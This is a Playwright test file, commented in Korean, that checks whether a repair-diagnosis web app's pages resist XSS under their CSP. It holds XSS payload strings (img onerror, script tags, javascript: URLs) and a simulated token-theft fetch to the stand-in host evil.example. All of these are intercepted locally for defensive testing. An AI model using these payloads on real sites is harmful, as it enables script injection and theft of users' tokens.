// XSS(악성 스크립트 끼워 넣기) 방어 점검: 시험판(preview/)과 프로토타입을 실제 브라우저로 열어 공격해 봐요.
// 실행: npm i --no-save playwright && npx playwright install chromium && node --test tests/xss.test.cjs
// - https://hcb22.github.io 요청은 이 저장소 파일로 대신 답해서, 배포하기 전에 배포된 것과 같은 주소로 점검해요.
// - Supabase에는 절대 진짜 요청을 보내지 않아요(가짜 답으로 대신).
// - LIVE=1 이면 카카오맵·Turnstile 스크립트를 진짜로 불러와 CSP가 막지 않는지도 봐요(GitHub Actions에서 실행).
const { test, before, after } = require("node:test");
const assert = require("node:assert/strict");
const fs = require("node:fs");
const path = require("node:path");
const { chromium } = require("playwright");

const ROOT = path.join(__dirname, "..");
const BASE = "https://hcb22.github.io/ai-productmanager/";
const EVIL = "https://evil.example/";
const MIME = { ".html": "text/html; charset=utf-8", ".js": "text/javascript; charset=utf-8", ".json": "application/json" };
const X = `"'><img src=x onerror="window.__xss=1"><script>window.__xss=1</script>`;
const CORS = { "access-control-allow-origin": "*", "access-control-allow-headers": "*", "access-control-allow-methods": "*" };

let browser;
before(async () => { browser = await chromium.launch(); });
after(async () => { await browser?.close(); });

// opt.store: 미리 넣어 둘 localStorage, opt.ai: 가짜 AI 답, opt.kakao: 가짜 카카오 SDK 코드, opt.live: 바깥 요청을 진짜로 보냄
async function open(file, opt = {}) {
  const ctx = await browser.newContext({ permissions: ["geolocation"], geolocation: opt.geo || { latitude: 35.858, longitude: 128.63 }, locale: "ko-KR" });
  const page = await ctx.newPage();
  const log = { evil: [], violations: [], errors: [] };
  page.on("pageerror", (e) => log.errors.push(e.message));
  // wasm-eval은 사진 확인 모델의 long.js가 "되면 쓰고 안 되면 일반 계산"으로 넘어가는 자리라 막혀도 괜찮아요
  await page.exposeFunction("__violation", (v) => { if (!v.includes("wasm-eval")) log.violations.push(v); });
  await page.addInitScript((store) => {
    document.addEventListener("securitypolicyviolation", (e) => window.__violation(`${e.effectiveDirective} ${e.blockedURI} @ ${e.sourceFile}`));
    for (const [k, v] of Object.entries(store)) localStorage.setItem(k, typeof v === "string" ? v : JSON.stringify(v));
  }, opt.store || {});
  await ctx.route("**/*", async (route) => {
    const u = new URL(route.request().url());
    if (u.href.startsWith(BASE)) {
      const f = path.join(ROOT, decodeURIComponent(u.pathname.slice("/ai-productmanager/".length)));
      if (!fs.existsSync(f)) return route.fulfill({ status: 404, body: "" });
      // 진짜 캡차 점검 때는 Cloudflare가 주는 "항상 통과" 시험용 사이트 키로 바꿔서 토큰이 나오는지 봐요
      const body = opt.live && f.endsWith("config.js") ? fs.readFileSync(f, "utf8").replace(/TURNSTILE_SITE_KEY: "[^"]*"/, 'TURNSTILE_SITE_KEY: "1x00000000000000000000AA"') : fs.readFileSync(f);
      return route.fulfill({ body, contentType: MIME[path.extname(f)] || "application/octet-stream" });
    }
    if (u.hostname.endsWith(".supabase.co")) {
      if (route.request().method() === "OPTIONS") return route.fulfill({ status: 204, headers: CORS });
      if (u.pathname.endsWith("/signup")) log.captcha = route.request().postDataJSON()?.gotrue_meta_security?.captcha_token;
      const body = u.pathname.endsWith("/ai-diagnose") ? opt.ai : u.pathname.startsWith("/rest/") ? [] : { error: "test" };
      return route.fulfill({ status: body ? 200 : 503, headers: CORS, json: body || {} });
    }
    if (u.href.startsWith(EVIL)) { log.evil.push(u.href); return route.fulfill({ headers: CORS, contentType: "text/javascript", body: "window.__xss=1" }); }
    if (opt.kakao && u.hostname === "dapi.kakao.com") return route.fulfill({ contentType: "text/javascript", body: opt.kakao });
    if (opt.live) return route.continue();
    return route.fulfill({ status: 200, headers: CORS, contentType: /css/.test(u.href) ? "text/css" : "text/javascript", body: "" });
  });
  await page.goto(BASE + file, { waitUntil: "load" });
  return { page, log, close: () => ctx.close() };
}

const session = { access: "test-access", refresh: "test-refresh", exp: 4102444800, uid: "00000000-0000-4000-8000-000000000000" };
const ready = { "fot-nick": "시험이", "fot-consent": { v: "v2", save: false }, "fot-ai": { v: "v4", on: false }, "fot-loc": { v: "v3", ok: true } };

// 공격 글자가 태그로 살아나지 않고 글자 그대로만 보여야 해요 (CSP가 막아 주기 전에, 화면 코드 자체가 막는지)
async function assertInert(page) {
  assert.equal(await page.locator('img[src="x"], #main script, #callView script').count(), 0, "공격 글자가 HTML 태그로 들어갔어요");
  assert.equal(await page.evaluate(() => window.__xss), undefined, "공격 스크립트가 실행됐어요");
}

const PAGES = ["preview/index.html", "preview/diagnose/index.html", "preview/diagnose/privacy.html", "preview/diagnose/location-terms.html", "preview/admin/index.html", "prototype/index.html"];
for (const file of PAGES) {
  test(`${file}: CSP를 켜도 화면이 정상으로 떠요`, async () => {
    const { page, log, close } = await open(file);
    assert.ok((await page.locator("h1").first().innerText()).length > 0);
    assert.deepEqual(log.errors, []);
    assert.deepEqual(log.violations, []);
    await close();
  });

  test(`${file}: 끼워 넣은 스크립트는 실행되지 않아요`, async () => {
    const { page, log, close } = await open(file);
    // 화면 코드에 실수로 구멍이 생겼다고 치고, 공격 HTML을 직접 넣어 봐요
    await page.evaluate((evil) => {
      const d = document.createElement("div");
      d.innerHTML = `<img src="x" onerror="window.__xss=1"><a id="jsurl" href="javascript:window.__xss=1">x</a><form id="f" action="${evil}form"><input name="a"></form>`;
      document.body.append(d);
      const inline = document.createElement("script"); inline.textContent = "window.__xss=1"; document.body.append(inline);
      const ext = document.createElement("script"); ext.src = evil + "a.js"; document.body.append(ext);
      const base = document.createElement("base"); base.href = evil; document.head.prepend(base);
      const late = document.createElement("script"); late.src = "late.js"; document.body.append(late);
      document.getElementById("jsurl").click();
      document.getElementById("f").submit();
      return fetch(evil + "steal?token=1").catch(() => {});
    }, EVIL);
    await page.waitForTimeout(400);
    assert.equal(await page.evaluate(() => window.__xss), undefined, "공격 스크립트가 실행됐어요");
    assert.deepEqual(log.evil, [], "허락하지 않은 주소로 요청이 나갔어요");
    await close();
  });
}

const aiEvil = { candidates: [{ likelihood: X, reason: X }], unsure: false, route: "service_center", observation: X, productGuess: X, label: { maker: X, tel: X, kcNumber: X }, model: X };
const kettleFault = () => /id: "([a-z_0-9-]+)", itemId: "kettle"/.exec(fs.readFileSync(path.join(ROOT, "app/src/data/faults.ts"), "utf8"))[1];
const PNG = Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==", "base64");

test("지난 진단·닉네임에 든 공격 글자는 글자로만 보여요", async () => {
  const hist = [{ category: "appliance", itemId: "other_appliance", otherName: X, date: X, title: X, cause: X, brand: "other", symptom: "전원이 안 켜져요 " + X, age: "1to3", productName: X, purchase: "unknown", ai: null }];
  const { page, close } = await open("preview/diagnose/index.html", { store: { ...ready, "fot-nick": X, "fot-history": hist } });
  assert.match(await page.locator("#main").innerText(), /onerror/);
  await assertInert(page);
  await page.click("[data-hist='0']");
  await page.waitForSelector(".verdict");
  await assertInert(page);
  await page.click("[data-go='callView']");
  assert.match(await page.locator("#callView").innerText(), /onerror/);
  await assertInert(page);
  await close();
});

test("사진 진단: AI 답에 든 공격 글자는 글자로만 보이고, 사진 확인도 그대로 돼요", async () => {
  const ai = { ...aiEvil, candidates: [{ ...aiEvil.candidates[0], faultId: kettleFault() }] };
  const { page, log, close } = await open("preview/diagnose/index.html", { ai, store: { ...ready, "fot-ai": { v: "v4", on: true }, "fot-sb-session": session } });
  await page.click("[data-go='s1']");
  await page.click("[data-cat='appliance']");
  await page.click("[data-item='kettle']");
  await page.click("#s1Next");
  await page.setInputFiles("#file", { name: "a.png", mimeType: "image/png", buffer: PNG });
  await page.waitForSelector(".preview img");
  assert.ok(await page.locator(".preview img").evaluate((i) => i.decode().then(() => i.naturalWidth)));
  await page.click(".next[data-go='s3']");
  await page.fill("#symptom", X);
  // 휴대폰 안 사진 확인(TensorFlow.js)이 CSP 안에서 실제로 계산되는지
  const checked = await page.evaluate(async () => {
    const sc = document.createElement("script"); sc.src = "photo-check.js";
    await new Promise((ok, no) => { sc.onload = ok; sc.onerror = no; document.head.append(sc); });
    const c = document.createElement("canvas"); c.width = c.height = 64;
    return typeof (await window.FXPhoto.checkPhoto(c.toDataURL("image/jpeg"), "model/model.json")).notProduct;
  });
  assert.equal(checked, "number");
  await page.click("#run");
  await page.waitForSelector(".verdict", { timeout: 60000 });
  await assertInert(page);
  assert.deepEqual(log.violations, []);
  assert.deepEqual(log.errors, []);
  await close();
});

async function toNearby(page) {
  await page.click("[data-go='s1']");
  await page.click("[data-cat='clothing']");
  await page.click("[data-item='bag']");
  await page.click("#s1Next");
  await page.click(".next[data-go='s3']");
  await page.click("[data-hint='끈·손잡이가 끊어졌어요']");
  await page.click("#run");
  await page.click("[data-near]");
}

test("카카오맵 검색 결과에 든 공격 글자는 글자로만 보여요", async () => {
  const row = { place_name: X, road_address_name: X, address_name: X, phone: X, distance: "10", x: X, y: X, place_url: "javascript:window.__xss=1" };
  const kakao = `window.kakao={maps:{load:(f)=>f(),LatLng:function(){},services:{Status:{OK:"OK",ZERO_RESULT:"Z"},SortBy:{DISTANCE:1},Places:function(){this.keywordSearch=(q,cb)=>cb([${JSON.stringify(row).replace(/<\//g, "<\\/")}],"OK")}}}}`;
  const { page, close } = await open("preview/diagnose/index.html", { kakao, store: ready });
  await toNearby(page);
  await page.waitForSelector(".places");
  assert.match(await page.locator(".places").innerText(), /onerror/);
  await assertInert(page);
  assert.equal(await page.locator('a[href^="javascript:"]').count(), 0);
  await close();
});

test("진짜 카카오맵 검색과 Turnstile이 CSP에 막히지 않아요", { skip: !process.env.LIVE && "LIVE=1 일 때만" }, async () => {
  const { page, log, close } = await open("preview/diagnose/index.html", { live: true, store: ready });
  await toNearby(page);
  await page.waitForSelector(".near .places, .near .warn", { timeout: 30000 });
  const near = await page.locator(".near").innerText();
  await page.evaluate(() => window.FOTCloud.start("시험이").catch(() => {}));  // 캡차 → 가짜 가입 요청까지
  const fonts = await page.evaluate(() => document.fonts.ready.then(() => [...document.fonts].filter((f) => f.status === "loaded").length));
  console.log(JSON.stringify({ near: near.slice(0, 300), captcha: !!log.captcha, fonts, violations: log.violations, errors: log.errors }));
  // 바깥 스크립트가 "eval을 쓸 수 있나" 떠보는 것은 막혀도 돼요. 아래에서 기능이 실제로 되는지 확인하니까요
  assert.deepEqual(log.violations.filter((v) => !(v.startsWith("script-src eval") && !v.includes(BASE))), []);
  assert.match(near, /길찾기/, "카카오 검색 결과가 나오지 않았어요");
  assert.ok(log.captcha, "Turnstile 토큰을 받지 못했어요");
  assert.ok(fonts > 0, "글꼴을 불러오지 못했어요");
  await close();
});

test("진짜 카카오 지도에 의류수거함 핀이 그려져요", { skip: !process.env.LIVE && "LIVE=1 일 때만" }, async () => {
  const { page, log, close } = await open("preview/diagnose/index.html", { live: true, store: ready, geo: { latitude: 37.6069, longitude: 127.0491 } });
  await page.click("[data-go='s1']"); await page.click("[data-cat='clothing']"); await page.click("[data-item='shirt']");
  await page.click("#s1Next"); await page.click(".next[data-go='s3']"); await page.click("[data-hint='구멍이 났어요·찢어졌어요']");
  await page.locator("details", { has: page.locator("#priceText") }).evaluate((d) => { d.open = true; });
  await page.fill("#priceText", "5000"); await page.click("#run");
  await page.click("[data-near='의류수거함']");
  await page.waitForSelector("#binMap .pin.me", { timeout: 30000 });
  // 지도 그림이 실제로 받아졌는지 (CSP가 막으면 naturalWidth가 0)
  await page.waitForFunction(() => [...document.querySelectorAll("#binMap img")].filter((i) => i.naturalWidth >= 100).length >= 2, null, { timeout: 30000 });
  // 핀이 지도 칸 안에 있는지
  const out = await page.evaluate(() => { const b = document.getElementById("binMap").getBoundingClientRect(); return [...document.querySelectorAll("#binMap .pin")].filter((p) => { const r = p.getBoundingClientRect(); return r.left < b.left || r.right > b.right || r.top < b.top || r.bottom > b.bottom; }).length; });
  assert.equal(out, 0, "핀이 지도 밖에 있어요");
  assert.equal(await page.locator("#binMap .pin").count(), 4);
  assert.deepEqual(log.violations.filter((v) => !(v.startsWith("script-src eval") && !v.includes(BASE))), []);
  assert.deepEqual(log.errors, []);
  if (process.env.SHOT_DIR) await page.locator(".near").screenshot({ path: `${process.env.SHOT_DIR}/bins-live.png` });
  await close();
});
